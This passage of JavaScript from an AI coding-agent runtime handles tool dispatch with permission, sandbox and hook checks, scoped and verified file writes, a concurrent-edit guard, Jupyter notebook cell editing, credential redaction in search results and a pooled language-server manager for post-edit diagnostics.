      interaction: context.interaction,
      sessionId: context.sessionId || null,
      turnId: context.turnId || null,
      toolCallId: context.toolCallId || null,
      workflowEffectId: context.workflowEffectId || null,
      workflowChildEffectId: context.workflowChildEffectId || null,
      workflowChildSequence: context.workflowChildSequence || null,
      workflowEffectProtocol: context.workflowEffectProtocol || null,
      // Parent LLM config — documented at toolContext as forwarded to
      // spawn_sub_agent for provider/key inheritance; without this line it
      // never actually reached executeToolInner (sub-agents silently fell
      // back to config defaults and their usage was mis-attributed).
      llmOptions: context.llmOptions || null,
      // A spawned child is part of the same governed model run. Preserve the
      // already-captured ingress through the tool dispatcher so the child
      // cannot fall through to an unauthenticated provider boundary.
      evolutionIngress: context.evolutionIngress ?? null,
      // 用量归因: shared per-run sink for child-loop (sub-agent / isolated
      // skill) token usage, drained by agentLoop as attributed events.
      subAgentUsageSink: context.subAgentUsageSink || null,
      strictUsageTelemetry: context.strictUsageTelemetry === true,
      onUsageBoundary: context.onUsageBoundary || null,
      onUsageSettlement: context.onUsageSettlement || null,
      onProviderReceipt: context.onProviderReceipt || null,
      onToolCallBoundary: context.onToolCallBoundary || null,
      onToolCallSettlement: context.onToolCallSettlement || null,
      hookTraceId: context.hookTraceId || null,
      skillLifecycleMode: context.skillLifecycleMode || "active",
      backgroundUsageFailureState: context.backgroundUsageFailureState || null,
      planManager,
      permissionRules: context.permissionRules || null,
      permissionRulesProvider: context.permissionRulesProvider || null,
      effectiveAllowedToolNames: context.effectiveAllowedToolNames ?? null,
      hostManagedToolPolicy: context.hostManagedToolPolicy || null,
      hostManagedToolPolicyAuthority: hostPolicyAuthority,
      externalToolDescriptors: context.externalToolDescriptors || null,
      externalToolExecutors: context.externalToolExecutors || null,
      mcpClient: context.mcpClient || null,
      mcpToolCatalog: context.mcpToolCatalog || null,
      mcpCatalogBinding: context.mcpCatalogBinding || null,
      mcpHostClient: context.mcpHostClient || context.mcpClient || null,
      mcpCallLedger: context.mcpCallLedger || null,
      mcpConflictScheduler: context.mcpConflictScheduler || null,
      mcpDispatchAdmission: context.mcpDispatchAdmission || null,
      subtreeInstructionScope:
        context.subtreeInstructionScope || context.sessionId || "__legacy__",
      shellPolicyOverrides: context.shellPolicyOverrides || null,
      classifyAllShell: context.classifyAllShell === true,
      nonBlockingShell: context.nonBlockingShell === true,
      approvalGate: context.approvalGate || null,
      shellConfirm: context.shellConfirm || null,
      additionalDirectories: context.additionalDirectories || null,
      sandbox: context.sandbox || null,
      ruleAllowed,
      settingsVerdict,
      shellDispatchPolicyAuthority,
      subAgentDepth: context.subAgentDepth || 0,
      subAgentBudget: context.subAgentBudget || null,
      sessionBudget: context.sessionBudget || null,
      hostResourceBudget: context.hostResourceBudget || null,
      readFileCache: context.readFileCache || null,
      readFileAccess,
      candidateExportCheck: context.candidateExportCheck,
      reviewSnapshotRead: context.reviewSnapshotRead,
      readFilePageMaxChars: context.readFilePageMaxChars,
      readFileLoopGuard: context.readFileLoopGuard || null,
      taskProgressTracker: context.taskProgressTracker || null,
      // Effective contract of THIS loop (parent ceiling for a nested spawn) +
      // the MCP tool definitions this loop exposes (inheritable by a spawn).
      subAgentContract: context.subAgentContract || null,
      extraToolDefinitions: context.extraToolDefinitions || null,
      // Parent memory source — forwarded so a memory-granted spawn inherits it.
      memoryDb: context.memoryDb || null,
      permanentMemory: context.permanentMemory || null,
      interactiveApproval: context.interactiveApproval || false,
      settingsHooks: context.settingsHooks || null,
      signal: context.signal || null,
      backgroundSubAgents: context.backgroundSubAgents || null,
      toolAdmission: context.toolAdmission || null,
      unattendedActionPolicy: context.unattendedActionPolicy || null,
      managedCheckpoint: context.managedCheckpoint === true,
      fileMutationScope: context.fileMutationScope || null,
      hermeticExecution: context.hermeticExecution === true,
      browserEvidenceBinding: context.browserEvidenceBinding || null,
      browserOriginGrants: context.browserOriginGrants || null,
      browserExpectedGrantRevisions:
        context.browserExpectedGrantRevisions || null,
      browserReplaySourceEnvelope: context.browserReplaySourceEnvelope || null,
      browserReplayAllowSideEffects:
        context.browserReplayAllowSideEffects === true,
      browserReplayAllowCredentials:
        context.browserReplayAllowCredentials === true,
    });
  } catch (err) {
    if (!planReadOnlyFenceActive && context.hermeticExecution !== true) {
      try {
        await executeHooksV2Event(
          "ToolError",
          {
            tool: name,
            tool_name: name,
            tool_input: args,
            error: err.message,
            cwd,
          },
          {
            hookDb,
            settingsHooks: context.settingsHooks,
            matchTarget: name,
            cwd,
          },
        );
      } catch (error) {
        recordObserveHookIncident("ToolError", "canonical", error);
      }
    }
    throw err;
  } finally {
    sessionBudgetTool?.end?.();
  }

  const durationMs = Date.now() - startTime;
  const status = toolResult?.error ? "error" : "completed";
  const telemetryRecord = createToolTelemetryRecord({
    descriptor: runtimeDescriptor,
    status,
    durationMs,
    sessionId: context.sessionId || null,
    metadata: { args },
  });
  if (toolResult && typeof toolResult === "object") {
    toolResult.toolTelemetryRecord = telemetryRecord;
    if (context.toolAttribution) {
      toolResult.toolAttribution = context.toolAttribution;
    }
  }

  // Canonical PostToolUse dispatch. SQLite and settings definitions are input
  // adapters; Hooks v2 is the only scheduler/decision/audit runtime.
  if (
    !planReadOnlyFenceActive &&
    context.hermeticExecution !== true &&
    toolResult &&
    typeof toolResult === "object"
  ) {
    try {
      const outcome = await executeHooksV2Event(
        "PostToolUse",
        {
          schema_version: 1,
          event_id: `evt_${randomUUID().replaceAll("-", "").slice(0, 16)}`,
          hook_event_name: "PostToolUse",
          tool_name: umbrellaFor(name),
          raw_tool_name: name,
          tool_input: args,
          tool_response: JSON.stringify(toolResult).substring(0, 2000),
          cwd,
          session_id: context.sessionId || null,
          ...(context.hookTraceId ? { trace_id: context.hookTraceId } : {}),
          ...(context.hookParentId ? { parent_id: context.hookParentId } : {}),
        },
        {
          settingsHooks: context.settingsHooks,
          hookDb,
          matchTarget: name,
          cwd,
          asyncDispatcher:
            context.hookSupervisor &&
            typeof context.hookSupervisor.dispatch === "function"
              ? (hook, payload) =>
                  context.hookSupervisor.dispatch(
                    [hook.legacyHook || hook],
                    payload,
                    { cwd, broker },
                  )
              : null,
          skipAsyncWithoutDispatcher: true,
        },
      );
      for (const hookResult of outcome.results || []) {
        if (
          hookResult?.status === "error" &&
          String(hookResult.hookId || "").startsWith("settings:")
        ) {
          recordObserveHookIncident(
            "PostToolUse",
            "settings-command",
            hookResult.error || "hook command failed",
          );
        }
      }
      const feedback = outcome.results?.find(
        (entry) =>
          entry.status === "success" &&
          entry.result &&
          ["block", "deny"].includes(
            String(
              entry.result.decision ||
                entry.result.permissionDecision ||
                entry.result.hookSpecificOutput?.permissionDecision ||
                "",
            ).toLowerCase(),
          ),
      );
      const reason = feedback?.result?.reason;
      if (reason) toolResult.hookFeedback = reason;
    } catch (error) {
      recordObserveHookIncident("PostToolUse", "canonical", error);
    }
  }

  // settings.json SubagentStop hooks: fire when a `spawn_sub_agent` tool call
  // finishes (Claude-Code SubagentStop parity). The subagent has already
  // returned its summary, so this is observe + feedback rather than force-
  // continue: a `block` reason is surfaced to the PARENT agent as hookFeedback
  // so it can react (e.g. re-spawn or adjust), mirroring PostToolUse.
  if (
    name === "spawn_sub_agent" &&
    context.settingsHooks &&
    toolResult &&
    typeof toolResult === "object" &&
    // Background spawns return a "running" handle here — their SubagentStop
    // fires later, when the RESULT is drained into the conversation.
    !(toolResult.background === true && toolResult.status === "running")
  ) {
    try {
      const outcome = await runObserveHooks(
        context.settingsHooks,
        "SubagentStop",
        {
          stop_hook_active: false,
          session_id: context.sessionId || null,
          subagent_response:
            typeof toolResult === "object"
              ? JSON.stringify(toolResult).substring(0, 2000)
              : String(toolResult).substring(0, 2000),
        },
        {
          cwd,
          traceId: context.hookTraceId || null,
          parentId: context.hookParentId || null,
        },
      );
      if (outcome.decision === "block" && outcome.reason) {
        toolResult.hookFeedback = toolResult.hookFeedback
          ? `${toolResult.hookFeedback}\n${outcome.reason}`
          : outcome.reason;
      }
    } catch (error) {
      recordObserveHookIncident("SubagentStop", "settings-command", error);
    }
  }

  // IDE post-edit diagnostics (Claude-Code parity): after a successful file
  // mutation with an IDE bridge connected, pull the editor's fresh
  // error/warning diagnostics for that file into the tool result so the model
  // can fix what it just broke in the same loop. Best-effort, bounded;
  // CC_IDE_CONTEXT=0 disables alongside prompt-time context.
  if (
    (name === "write_file" ||
      name === "edit_file" ||
      name === "edit_file_hashed" ||
      name === "notebook_edit") &&
    toolResult &&
    typeof toolResult === "object" &&
    !toolResult.error &&
    args?.path &&
    (context.mcpHostClient || context.mcpClient) &&
    context.externalToolExecutors
  ) {
    try {
      const { collectIdeDiagnostics, formatIdeDiagnostics } =
        await import("../lib/ide-context.js");
      const diags = await collectIdeDiagnostics(
        {
          mcpClient: context.mcpHostClient || context.mcpClient,
          externalToolExecutors: context.externalToolExecutors,
        },
        path.resolve(cwd, args.path),
      );
      const feedback = formatIdeDiagnostics(diags);
      if (feedback) toolResult.ideDiagnostics = feedback;
    } catch (_err) {
      // diagnostics feedback is optional polish — never fail the tool
    }
  }

  if (
    observeHookIncidents.length > 0 &&
    toolResult &&
    typeof toolResult === "object"
  ) {
    toolResult.hookIncidents = observeHookIncidents;
  }

  return toolResult;
}

/**
 * Write a file then verify the on-disk byte count matches the intended
 * content. Network drives and cloud-synced folders (OneDrive / Dropbox /
 * Google Drive) can silently truncate a write or leave a 0-byte file; without
 * this check the agent reports `success` on a corrupted write and moves on.
 * Parity with Claude-Code 2.1.181 ("Fixed Write/Edit producing 0-byte or
 * truncated files on network drives and cloud-synced folders").
 *
 * Returns `{ size }` (actual on-disk bytes) on success, or `{ error }`
 * describing the truncation so the caller surfaces it as a tool error instead
 * of a false success. `fsImpl` is injectable for unit tests.
 */
export function writeFileVerified(filePath, content, fsImpl = fs) {
  const expected = Buffer.byteLength(content, "utf8");
  fsImpl.writeFileSync(filePath, content, "utf8");
  let actual;
  try {
    actual = fsImpl.statSync(filePath).size;
  } catch (err) {
    return {
      error: `Write verification failed: cannot stat ${filePath} after writing (${err.message}). The file may be on an unreliable network or cloud-synced drive.`,
    };
  }
  if (actual !== expected) {
    return {
      error: `Write truncated: expected ${expected} bytes but only ${actual} reached disk for ${filePath}. A network drive or cloud-sync folder (OneDrive/Dropbox/Google Drive) may have interrupted the write — retry, or write to a local path.`,
    };
  }
  return { size: actual };
}

async function writeFileVerifiedWithinExactScope(
  fileMutationScope,
  requestedPath,
  content,
  cwd,
  signal,
) {
  let scope;
  let relativePath;
  let binding;
  let state;
  try {
    scope = normalizeExactFileMutationScope(fileMutationScope, { cwd });
    relativePath = exactRepoRelativeFilePath(requestedPath);
    binding = scope.bindings.find(
      (candidate) => candidate.relativePath === relativePath,
    );
    if (!binding) throw new Error("path is not in the exact allowed file set");
    state = verifyExactBindingState(scope, binding);
  } catch (error) {
    return {
      error: `[File Mutation Scope] Bound write refused: ${error.message}`,
      policy: {
        decision: "deny",
        via: "exact-file-mutation-scope",
        reason: "path-identity-changed",
      },
    };
  }

  const expected = Buffer.byteLength(content, "utf8");
  let descriptor;
  let temporaryPath;
  let temporaryIdentity;
  let replacementCommitted = false;
  try {
    signal?.throwIfAborted();
    // Never truncate the bound inode: it may be renamed outside the authorized
    // worktree after the guard. Stage new bytes in the same verified directory
    // and replace only the authorized pathname atomically. A concurrent rename
    // can move the old inode, but cannot turn this write into a mutation of it.
    const source = lstatIdentity(binding.absolutePath);
    if (
      !source.stats.isFile() ||
      source.stats.nlink !== 1n ||
      !sameFilesystemIdentity(source.identity, state.fileIdentity, {
        content: true,
      })
    ) {
      throw new Error("source file no longer matches the bound identity");
    }

    const directory = path.dirname(binding.absolutePath);
    temporaryPath = path.join(
      directory,
      `.chainlesschain-fix-${process.pid}-${randomUUID()}.tmp`,
    );
    const noFollow = fs.constants.O_NOFOLLOW || 0;
    descriptor = fs.openSync(
      temporaryPath,
      fs.constants.O_WRONLY |
        fs.constants.O_CREAT |
        fs.constants.O_EXCL |
        noFollow,
      Number(source.stats.mode & 0o777n),
    );
    const openedTemporary = fs.fstatSync(descriptor, { bigint: true });
    temporaryIdentity = filesystemIdentity(openedTemporary);
    if (!openedTemporary.isFile() || openedTemporary.nlink !== 1n) {
      throw new Error("staged file did not open as one regular file");
    }
    if (process.platform !== "win32") {
      fs.fchmodSync(descriptor, Number(source.stats.mode & 0o777n));
    }
    fs.writeFileSync(descriptor, content, { encoding: "utf8" });
    fs.fsyncSync(descriptor);
    const staged = fs.fstatSync(descriptor, { bigint: true });
    const stagedIdentity = filesystemIdentity(staged);
    if (
      !staged.isFile() ||
      staged.nlink !== 1n ||
      !sameFilesystemIdentity(stagedIdentity, temporaryIdentity) ||
      staged.size !== BigInt(expected)
    ) {
      throw new Error("staged write verification failed");
    }

    for (let attempt = 0; ; attempt++) {
      signal?.throwIfAborted();
      // Keep one staged file across Windows sharing violations. Recheck the
      // original bytes and both path identities before each atomic replacement.
      const current = verifyExactBindingState(scope, binding);
      if (
        !sameFilesystemIdentity(current.fileIdentity, source.identity, {
          content: true,
        })
      ) {
        throw new Error("source file changed while staging replacement");
      }
      const stagedPath = lstatIdentity(temporaryPath);
      const stagedPathMatches =
        process.platform === "win32"
          ? pathMatchesOpenedFileIdentitySync(temporaryPath, staged, {
              stateFields: EXACT_FILE_MUTATION_OPENED_STATE_FIELDS,
            })
          : sameFilesystemIdentity(stagedPath.identity, stagedIdentity, {
              content: true,
            });
      if (
        !stagedPath.stats.isFile() ||
        stagedPath.stats.nlink !== 1n ||
        !stagedPathMatches
      ) {
        throw new Error("staged file path changed identity or content");
      }
      try {
        fs.renameSync(temporaryPath, binding.absolutePath);
        break;
      } catch (error) {
        const waitMs = WINDOWS_FILE_REPLACE_RETRY_MS[attempt];
        if (
          process.platform !== "win32" ||
          waitMs === undefined ||
          !WINDOWS_FILE_REPLACE_LOCK_ERRORS.has(error.code)
        ) {
          throw error;
        }
        await delay(waitMs, undefined, { signal: signal ?? undefined });
      }
    }

    replacementCommitted = true;
    temporaryPath = undefined;

    const installed = lstatIdentity(binding.absolutePath);
    verifyExactScopeAncestors(state);
    const installedWriter =
      process.platform === "win32"
        ? fs.fstatSync(descriptor, { bigint: true })
        : staged;
    const installedPathMatches =
      process.platform === "win32"
        ? installedWriter.isFile() &&
          installedWriter.nlink === 1n &&
          sameOpenedFileIdentity(
            staged,
            installedWriter,
            EXACT_FILE_MUTATION_RENAME_STABLE_STATE_FIELDS,
          ) &&
          pathMatchesOpenedFileIdentitySync(
            binding.absolutePath,
            installedWriter,
            {
              stateFields: EXACT_FILE_MUTATION_OPENED_STATE_FIELDS,
            },
          )
        : sameFilesystemIdentity(installed.identity, stagedIdentity, {
            content: true,
          });
    if (
      !installed.stats.isFile() ||
      installed.stats.nlink !== 1n ||
      !installedPathMatches ||
      installed.stats.size !== BigInt(expected)
    ) {
      throw new Error("installed replacement failed identity verification");
    }
    state.fileIdentity = installed.identity;

    // POSIX needs a directory fsync to durably publish the rename. Windows
    // does not support fsync on directory handles through Node.
    if (process.platform !== "win32") {
      const directoryDescriptor = fs.openSync(directory, fs.constants.O_RDONLY);
      try {
        fs.fsyncSync(directoryDescriptor);
      } finally {
        fs.closeSync(directoryDescriptor);
      }
    }
    return { size: Number(installed.stats.size) };
  } catch (error) {
    return {
      error: `[File Mutation Scope] Bound write failed: ${error.message}`,
      ...(replacementCommitted ? { outcomeUnknown: true } : {}),
      ...(temporaryPath
        ? {
            cleanupRequired: true,
            unsettledStage: path.basename(temporaryPath),
          }
        : {}),
      policy: {
        decision: "deny",
        via: "exact-file-mutation-scope",
        reason: replacementCommitted
          ? "bound-write-outcome-unknown"
          : "bound-write-failed",
      },
    };
  } finally {
    if (descriptor !== undefined) {
      try {
        fs.closeSync(descriptor);
      } catch {
        /* the write result already records the authoritative failure */
      }
    }
    // Never unlink a failed staging pathname here. Another process can replace
    // either that entry or its parent between any identity check and unlink;
    // preserving an explicitly reported orphan is safer than deleting an
    // unknown file. A separately authorized identity-aware maintenance pass
    // may reconcile it later.
  }
}

// ── Edit-concurrency (read-freshness) guard ──────────────────────────────
//
// Per-session map: resolved file path → the mtimeMs the agent last OBSERVED for
// it (via read_file, or the write/edit it just made). If a file's on-disk mtime
// is NEWER than that when the agent tries to edit it, an external process wrote
// the file between the agent's read and its edit — so the edit is refused and
// the agent is told to re-read, instead of clobbering the concurrent change on
// top of a stale understanding. A file the agent never observed is NOT blocked
// (first-touch / create stays frictionless). Disable with CC_EDIT_FRESHNESS=0.
const _fileObservedMtimes = new Map();

/** Record the current mtime of a file the agent just read or wrote. */
function _recordFileObservation(filePath, fsImpl = fs) {
  try {
    const stat = fsImpl.statSync(filePath);
    _fileObservedMtimes.set(filePath, stat.mtimeMs);
    return stat;
  } catch {
    /* best-effort — a stat failure just means no freshness baseline */
  }
}

function recordVerifiedWrite(filePath, guard, fileMutationScope, edit) {
  const stat = _recordFileObservation(filePath);
  guard?.invalidateFile?.(
    filePath,
    fileMutationScope && stat ? textFileVersion(stat) : undefined,
    stat ? { version: textFileVersion(stat), edit } : undefined,
  );
}

function literalEditFailure(guard, filePath, content, oldString, count) {
  if (!guard?.literalEditRecovery) return {};
  try {
    return guard.literalEditRecovery(
      filePath,
      textFileVersion(fs.statSync(filePath)),
      content,
      oldString,
      count,
    );
  } catch {
    // A racing save must not hide the original edit failure.
    return {};
  }
}

/**
 * Return an error string when `filePath` changed on disk since the agent last
 * observed it (external concurrent edit), else null (fresh, un-observed, or
 * disabled).
 */
function _checkFileFreshness(filePath, fsImpl = fs) {
  if (process.env.CC_EDIT_FRESHNESS === "0") return null;
  const known = _fileObservedMtimes.get(filePath);
  if (known === undefined) return null; // never observed → don't block
  let current;
  try {
    current = fsImpl.statSync(filePath).mtimeMs;
  } catch {
    return null;
  }
  if (current > known) {
    return (
      `File changed on disk since you last read it: ${filePath}. Another ` +
      `process modified it after your last read — re-read the file before ` +
      `editing so your change is based on its current content (this guard ` +
      `prevents silently clobbering a concurrent edit; set CC_EDIT_FRESHNESS=0 ` +
      `to disable).`
    );
  }
  return null;
}

/** Clear the read-freshness map (new session / tests). */
export function _resetFileFreshness() {
  _fileObservedMtimes.clear();
  utf16ReadVersions.clear();
}

// Short, stable-ish id for a freshly inserted notebook cell (nbformat 4.5+).
function _newNotebookCellId() {
  return Math.random().toString(36).slice(2, 10);
}

/**
 * Apply a single cell edit to a Jupyter notebook (.ipynb) given its raw text.
 * Pure (no fs) + exported for tests. Returns `{ text, summary, cellId }` on
 * success or `{ error }` on any validation failure — the caller writes `text`.
 *
 * edit_mode:
 *   - "replace" (default): overwrite the target cell's source; a code cell also
 *     gets outputs=[] + execution_count=null (stale output would be misleading).
 *   - "insert": add a new cell of `cell_type` after the target (or at the top
 *     when no target is given).
 *   - "delete": remove the target cell.
 * Target = cell_id (preferred) or 0-based cell_index.
 */
export function editNotebookCell(notebookText, args = {}) {
  let nb;
  try {
    nb = JSON.parse(notebookText);
  } catch {
    return { error: "Notebook is not valid JSON (.ipynb)" };
  }
  if (!nb || !Array.isArray(nb.cells)) {
    return { error: "Not a valid notebook: missing cells[] (need nbformat 4)" };
  }
  const mode = args.edit_mode || "replace";
  if (!["replace", "insert", "delete"].includes(mode)) {
    return { error: `Unknown edit_mode "${mode}" (replace|insert|delete)` };
  }
  // .ipynb stores source as an array of lines that each KEEP their trailing \n.
  const toLines = (s) => {
    const t = String(s ?? "");
    return t === "" ? [] : t.split(/(?<=\n)/);
  };
  // Re-serialize with Jupyter's 1-space indent + trailing newline.
  const out = (summary, cellId) => ({
    text: JSON.stringify(nb, null, 1) + "\n",
    summary,
    cellId: cellId ?? null,
  });
  const locate = () => {
    if (args.cell_id != null) {
      return nb.cells.findIndex((c) => c && c.id === args.cell_id);
    }
    if (Number.isInteger(args.cell_index)) {
      return args.cell_index >= 0 && args.cell_index < nb.cells.length
        ? args.cell_index
        : -1;
    }
    return -2; // no locator supplied
  };

  if (mode === "insert") {
    if (typeof args.new_source !== "string") {
      return { error: "new_source is required for edit_mode 'insert'" };
    }
    const ct = args.cell_type;
    if (ct !== "code" && ct !== "markdown") {
      return {
        error:
          "cell_type ('code'|'markdown') is required for edit_mode 'insert'",
      };
    }
    const id = _newNotebookCellId();
    const cell =
      ct === "code"
        ? {
            cell_type: "code",
            id,
            metadata: {},
            source: toLines(args.new_source),
            outputs: [],
            execution_count: null,
          }
        : {
            cell_type: "markdown",
            id,
            metadata: {},
            source: toLines(args.new_source),
          };
    let at = 0;
    if (args.cell_id != null || Number.isInteger(args.cell_index)) {
      const idx = locate();
      if (idx < 0) return { error: "Target cell not found for insert" };
      at = idx + 1; // insert AFTER the target
    }
    nb.cells.splice(at, 0, cell);
    return out(`inserted ${ct} cell at index ${at}`, id);
  }

  // replace / delete both need an existing target
  const idx = locate();
  if (idx === -2) {
    return {
      error: "Provide cell_id or cell_index to identify the target cell",
    };
  }
  if (idx < 0) {
    return {
      error: `Target cell not found (${
        args.cell_id != null
          ? "cell_id " + args.cell_id
          : "cell_index " + args.cell_index
      })`,
    };
  }

  if (mode === "delete") {
    const [removed] = nb.cells.splice(idx, 1);
    return out(`deleted cell at index ${idx}`, removed?.id);
  }

  // replace
  if (typeof args.new_source !== "string") {
    return { error: "new_source is required for edit_mode 'replace'" };
  }
  const cell = nb.cells[idx];
  cell.source = toLines(args.new_source);
  if (cell.cell_type === "code") {
    cell.outputs = [];
    cell.execution_count = null;
  }
  return out(`replaced ${cell.cell_type} cell at index ${idx}`, cell.id);
}

/**
 * Render a Jupyter notebook (.ipynb) as a compact, token-cheap cell listing so
 * the model can locate cells (index + id + type + source) to edit with
 * notebook_edit — instead of drowning in raw JSON / base64 output blobs. Cell
 * OUTPUTS are summarized, not dumped. Pure + exported for tests; returns null
 * when the text is not a parseable nbformat-4 notebook (caller falls back to raw).
 */
export function renderNotebook(text) {
  let nb;
  try {
    nb = JSON.parse(text);
  } catch {
    return null;
  }
  if (!nb || !Array.isArray(nb.cells)) return null;
  const srcOf = (c) =>
    Array.isArray(c.source) ? c.source.join("") : String(c.source ?? "");
  const lines = [
    `Jupyter notebook — ${nb.cells.length} cell(s), nbformat ${nb.nbformat ?? "?"}. Edit cells with the notebook_edit tool (target by the id shown below). Pass raw:true to read_file for the underlying JSON.`,
    "",
  ];
  nb.cells.forEach((c, i) => {
    const id = c && c.id != null ? ` id=${c.id}` : "";
    lines.push(`── Cell ${i} [${(c && c.cell_type) || "?"}${id}] ──`);
    const src = srcOf(c || {});
    lines.push(src.length ? src.replace(/\n$/, "") : "(empty)");
    if (
      c &&
      c.cell_type === "code" &&
      Array.isArray(c.outputs) &&
      c.outputs.length
    ) {
      lines.push(`  ⟨${c.outputs.length} output(s) hidden⟩`);
    }
    lines.push("");
  });
  return lines.join("\n");
}

/**
 * Ingest the raw stdout of a search_files command into the shared hit
 * accumulator: split into lines, dedup via `seen`, redact credential-file
 * content hits, label multi-root results, and stop at the hit cap. Pure aside
 * from mutating the passed-in `seen`/`hits`/`redactedCreds` collectors.
 *
 * Shared by the success path AND the maxBuffer-overflow salvage path: a search
 * on a large tree (especially Windows, where `findstr`/`dir /s` have no `head`
 * cap) can exceed execSync's maxBuffer and throw ENOBUFS — but the error still
 * carries the first maxBuffer of matches in `err.stdout`, so the same ingest is
 * run on it instead of dropping every match as a false "no matches".
 *
 * @param {string} output  raw command stdout (or a truncated partial)
 * @param {object} ctx  { isContent, root, multiRoot, seen, hits, redactedCreds,
 *                        credentialFileReason, limit? }
 */
export function _ingestSearchOutput(output, ctx) {
  const limit = ctx.limit ?? 20;
  for (const line of String(output || "")
    .trim()
    .split("\n")) {
    const v = line.trim();
    const labeled = ctx.multiRoot ? `${ctx.root}: ${v}` : v;
    if (!v) continue;
    const key = ctx.fileKey ? ctx.fileKey(v) : labeled;
    if (!key || ctx.seen.has(key)) continue;
    if (ctx.isContent) {
      // content hit is `file:line:text` (findstr /n) or a bare filename
      // (grep -l); pull the source file and redact credential matches.
      const src = v.match(/^(.+?):\d+:/)?.[1] ?? v;
      if (ctx.credentialFileReason(src)) {
        ctx.redactedCreds.add(src.replace(/\\/g, "/"));
        ctx.seen.add(key);
        continue;
      }
    }
    ctx.seen.add(key);
    ctx.hits.push(labeled);
    if (ctx.hits.length >= limit) return;
  }
}

/**
 * Inner tool execution — no hooks, no plan-mode checks.
 */
// ─── Shared code-intelligence (LSP) pool ──────────────────────────────────
//
// A language server is expensive to start (spawns a process + indexes the
// project), so the `code_intelligence` tool reuses ONE warm CodeIntelligence
// per project root across tool calls within a run. To avoid the resource-leak
// trap (orphaned server processes / dangling timers), each root auto-disposes
// after an idle window, and a process-exit hook is registered once as a
// backstop. `coldStart:true` makes the first query per file wait for the
// project to load; warmed queries return immediately.
const _codeIntelPool = new Map(); // root -> { ci, idleTimer }
const CODE_INTEL_IDLE_MS = 60_000;
let _codeIntelExitHooked = false;

// Restart backoff between language-server re-spawns (P2 LSP): DEFAULT ON at a
// 1s base (1s→2s→4s→8s cap, see lsp-manager) so a server that crashes on
// startup can't burst `maxRestarts` spawns back-to-back before quarantine.
// `CC_LSP_RESTART_BACKOFF_MS` overrides the base; 0 restores the legacy
// immediate-respawn behavior.
const DEFAULT_LSP_RESTART_BACKOFF_MS = 1000;
function _lspRestartBackoffBaseMs() {
  const raw = process.env.CC_LSP_RESTART_BACKOFF_MS;
  if (raw !== undefined && raw !== "") {
    const n = Number(raw);
    if (Number.isFinite(n)) return Math.max(0, n);
  }
  return DEFAULT_LSP_RESTART_BACKOFF_MS;
}

export async function _getSharedCodeIntel(cwd) {
  const root = path.resolve(cwd || process.cwd());
  let entry = _codeIntelPool.get(root);
  if (!entry) {
    const { CodeIntelligence } =
      await import("../lib/lsp/code-intelligence.js");
    // Re-check AFTER the await: two concurrent callers (the parallel read-only
    // batch runs several `code_intelligence` calls at once) both observed an
    // empty pool before this `await import`, so without this guard both would
    // construct a CodeIntelligence — each spawning its own language server — and
    // the second `set` would orphan the first (leaked server process) while its
    // stale idle-timer, still bound to `root`, later evicts the wrong (warm,
    // in-use) entry. This is exactly the orphaned-server/dangling-timer trap the
    // pool exists to prevent. Construction below has NO further await, so once
    // one continuation wins the re-check the other reuses its entry — the window
    // is fully closed.
    entry = _codeIntelPool.get(root);
    if (!entry) {
      entry = {
        ci: new CodeIntelligence({
          projectRoot: root,
          coldStart: true,
          lspOptions: { restartBackoffBaseMs: _lspRestartBackoffBaseMs() },
        }),
        idleTimer: null,
      };
      _codeIntelPool.set(root, entry);
      if (!_codeIntelExitHooked) {
        _codeIntelExitHooked = true;
        process.once("exit", () => {
          for (const e of _codeIntelPool.values()) {
            try {
              e.ci.dispose();
            } catch {
              /* best-effort teardown on exit */
            }
          }
        });
      }
    }
  }
  if (entry.idleTimer) clearTimeout(entry.idleTimer);
  entry.idleTimer = setTimeout(() => {
    _codeIntelPool.delete(root);
    entry.ci.dispose().catch(() => {});
  }, CODE_INTEL_IDLE_MS);
  if (typeof entry.idleTimer.unref === "function") entry.idleTimer.unref();
  return entry.ci;
}

/** Dispose every pooled language server now (used by tests + explicit shutdown). */
export async function disposeSharedCodeIntel() {
  const entries = [..._codeIntelPool.values()];
  _codeIntelPool.clear();
  for (const e of entries) {
    if (e.idleTimer) clearTimeout(e.idleTimer);
  }
  await Promise.all(entries.map((e) => e.ci.dispose().catch(() => {})));
}

// Hard wall-clock cap so post-edit diagnostics never stall the agent: a cold
// language server can take seconds to load a project on the FIRST edit; after
// that the server is warm and answers in well under a second.
const EDIT_DIAGNOSTICS_WALL_MS = 6000;

/**
 * Best-effort "did this edit introduce a new error?" check. Run after a
 * successful workspace edit so the model sees fresh type/syntax errors in the
 * SAME turn instead of discovering them on the next build (the plan's
 * "编辑后执行增量诊断并将相关错误回喂 Agent"). Returns a compact array of
 * error/warning diagnostics, or null.
 *
 * Zero cost when no language server is installed for the file (probes first,
 * never cold-starts a server that isn't there) and fully bounded in time.
 * Disable entirely with CC_EDIT_DIAGNOSTICS=0.
 */
async function _postEditDiagnostics(filePath, cwd, additionalDirectories) {
  if (process.env.CC_EDIT_DIAGNOSTICS === "0") return null;
  // Multi-root workspace: resolve the server against the root that CONTAINS
  // the edited file (mirrors the code_intelligence handler) — editing a file
  // inside an `--add-dir` root probes/uses THAT project's language server
  // instead of degrading to "no diagnostics" via the cwd root. Single-root
  // sessions (no additionalDirectories) resolve to cwd exactly as before.
  let root;
  try {
    root = pickRootForFile(
      path.resolve(cwd || process.cwd(), filePath),
      workspaceRootsFor(cwd, additionalDirectories),
    );
  } catch {
    root = path.resolve(cwd || process.cwd());
  }
  let hasServer = false;
  try {
    const { languageIdForFile, resolveServer } =
      await import("../lib/lsp/lsp-server-registry.js");
    const languageId = languageIdForFile(filePath);
    if (!languageId) return null; // unsupported file type — no LSP, no cost
    hasServer = Boolean(resolveServer(languageId, root));
  } catch {
    return null;
  }
  if (!hasServer) return null;

  const query = (async () => {
    try {
      const ci = await _getSharedCodeIntel(root);
      const res = await ci.refreshFile(filePath, { timeoutMs: 3000 });
      if (!res || res.available === false) return null;
      const diags = (res.diagnostics || []).filter(
        (d) => d.severity === "error" || d.severity === "warning",
      );
      if (!diags.length) return null;
      // Bound by a TOKEN budget, severity-prioritized (errors survive over
      // warnings), replacing the arbitrary unsorted count-cap of 20. Guarantees
      // the model sees the most severe diagnostics first and can't be flooded by
      // a pathological diagnostics dump. Budget is overridable via
      // CC_EDIT_DIAGNOSTICS_TOKENS (default 2000).
      const { capDiagnostics } =
        await import("../lib/lsp/diagnostics-scheduler.js");
      const budget = Number(process.env.CC_EDIT_DIAGNOSTICS_TOKENS) || 2000;
      const { kept } = capDiagnostics(diags, { maxTokens: budget });
      return kept.length ? kept : null;
    } catch {
      return null;
    }
  })();

  let capTimer;
  const cap = new Promise((resolve) => {
